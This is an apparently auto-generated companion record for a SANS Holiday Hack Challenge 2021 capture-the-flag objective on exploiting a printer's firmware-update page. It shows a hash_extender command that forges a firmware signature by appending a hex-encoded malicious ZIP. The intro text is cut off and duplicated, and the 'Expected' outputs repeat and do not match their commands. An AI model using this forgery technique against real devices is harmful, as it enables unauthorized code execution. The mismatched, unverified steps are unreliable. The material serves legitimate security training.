# OBJECTIVE 7 - Printer exploitation

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E536875DF5149FC9`
> Repository: beta-j/SANS-Holiday-Hack-Challenge-2021
> Original path: OBJECTIVE 07 - Printer Exploitation.md
> Source: https://github.com/beta-j/SANS-Holiday-Hack-Challenge-2021/blob/c4aa4494b21d750b8922b0385edba9eb388ec02b/OBJECTIVE%2007%20-%20Printer%20Exploitation.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** SANS Holiday Hack Challenge 2021
**Difficulty:** 

## Description

Investigate the stolen Kringle Castle printer. Get shell access to read the contents of /var/spool/printer.log. What is the name of the last file printed (with a .xlsx extension)? Find Ruby Cyster in Jack's office for help with this objective.

## Concept

Investigate the stolen Kringle Castle printer. Get shell access to read the contents of /var/spool/printer.log. What is the name of the last file printed (with a .xlsx extension)? Find Ruby Cyster in Jack's office for help with this objective.

## Objective

Reproduce the documented solution for OBJECTIVE 7 - Printer exploitation and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 3. Getting Started
- 3. Getting Started (command 2)

## Tools

file, cyberchef

## Phases

### analysis: 3. Getting Started

If that last objective is anything to go by, things will start getting a lot tougher now… For this objective we are forwarded to a printer’s web interface. Looking around for a possible point of entry, the first thing that sticks out to me is the “Firmware Update” page which allows us to download the current firmware and upload new firmware to the printer – this fits perfectly with one of the hints I got from Ruby Cyster, who also hinted that we should pick apart the firmware and that it might b

```bash
┌──(kali㉿kali)-[~/printer_hack]
└─$ ./hash_extender/hash_extender --file firmware.zip --secret 16 --signature 2bab052bf894ea1a255886fde202f451476faba7b941439df629fdeb1ff0dc97 --append 504b0304140000000800ce7a9653b1009938420000005b0000000c001c006669726d776172652e62696e55540900030489c361fb8fc36175780b000104e803000004e803000075cbc11180200c04c03f55e0f8f76a0274f0c69064825abf15b8ff5d17542ae699c6b533328a3b8415fe546103b5d9a0f6d43ce32d81e966020fea7dc426d67fcb07504b01021e03140000000800ce7a9653b1009938420000005b0000000c0018000000000001000000ed81000000006669726d776172652e62696e55540500030489c36175780b000104e803000004e8030000504b0506000000000100010052000000880000000000 --append-format=hex
```

**Expected:** ┌──(kali㉿kali)-[~/printer_hack]
└─$ hex evil.zip 
504b0304140000000800ce7a9653b1009938420000005b0000000c001c006669726d776172652e62696e55540900030489c361fb8fc36175780b000104e803000004e803000075cbc11180200c04c03f55e0f8f76a0274f0c69064825abf15b8ff5d17542ae699c6b533328a3b8415fe546103b5d9a0f6d43ce32d81e966020fea7dc426d67fcb07504b01021e03140000000800ce7a9653b1009938420000005b0000000c0018000000000001000000ed81000000006669726d776172652e62696e55540500030489c36175780b000104e803000004e8030000504b0506000000000100010052000000880000000000
...
$ base64 -w 0 output.zip

### analysis: 3. Getting Started (command 2)

If that last objective is anything to go by, things will start getting a lot tougher now… For this objective we are forwarded to a printer’s web interface. Looking around for a possible point of entry, the first thing that sticks out to me is the “Firmware Update” page which allows us to download the current firmware and upload new firmware to the printer – this fits perfectly with one of the hints I got from Ruby Cyster, who also hinted that we should pick apart the firmware and that it might b

```bash
cat output_hex | xxd -r -p > output.zip
```

**Expected:** ┌──(kali㉿kali)-[~/printer_hack]
└─$ hex evil.zip 
504b0304140000000800ce7a9653b1009938420000005b0000000c001c006669726d776172652e62696e55540900030489c361fb8fc36175780b000104e803000004e803000075cbc11180200c04c03f55e0f8f76a0274f0c69064825abf15b8ff5d17542ae699c6b533328a3b8415fe546103b5d9a0f6d43ce32d81e966020fea7dc426d67fcb07504b01021e03140000000800ce7a9653b1009938420000005b0000000c0018000000000001000000ed81000000006669726d776172652e62696e55540500030489c36175780b000104e803000004e8030000504b0506000000000100010052000000880000000000
...
$ base64 -w 0 output.zip

## Source

- Repository: `beta-j/SANS-Holiday-Hack-Challenge-2021`
- Path: `OBJECTIVE 07 - Printer Exploitation.md`
- Commit: `c4aa4494b21d750b8922b0385edba9eb388ec02b`
- URL: https://github.com/beta-j/SANS-Holiday-Hack-Challenge-2021/blob/c4aa4494b21d750b8922b0385edba9eb388ec02b/OBJECTIVE%2007%20-%20Printer%20Exploitation.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
